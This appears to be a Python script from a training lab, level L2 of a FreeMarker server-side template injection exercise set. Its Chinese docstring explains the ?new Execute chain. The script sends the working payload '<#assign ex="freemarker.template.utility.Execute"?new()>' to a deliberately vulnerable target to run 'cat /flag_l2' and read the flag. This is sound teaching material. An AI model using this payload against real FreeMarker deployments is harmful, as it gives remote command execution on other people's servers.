"""L2 · ?new Execute 命令执行（19180）

FreeMarker 2.3.30 之前的默认配置里，?new 可以实例化任意 Java 类。
freemarker.template.utility.Execute 实现了 TemplateMethodModel 接口，
?new() 拿到它之后像函数一样调用，参数就是命令字符串——直接 RCE。

这就是 FreeMarker SSTI 最经典的利用：
    <#assign ex="freemarker.template.utility.Execute"?new()>
    ${ex("cat /flag_l2")}

靶场 vuln 模式显式设了 UNRESTRICTED_RESOLVER，保证这条链可用。

跑法：python3 02_rce.py
"""

import sys

from _util import VULN, exec_ftl, find_flag, render


def main():
    print("L2 · ?new Execute 命令执行\n")

    tpl = exec_ftl('"cat /flag_l2"')
    print("  模板参数:")
    print("    %s\n" % tpl)

    r = render(VULN, tpl)
    print("  rendered: %s" % r["rendered"].strip())

    flag = find_flag(r["rendered"])
    if not flag:
        print("[-] 没拿到 flag。", file=sys.stderr)
        return 1

    print("\n[+] L2 flag: %s" % flag)
    print("    要点：?new 能实例化任意类 = 模板可控处等价于命令执行。")
    print("    如果 resolver 不允许，这一步在 L5 会被直接挡住。\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
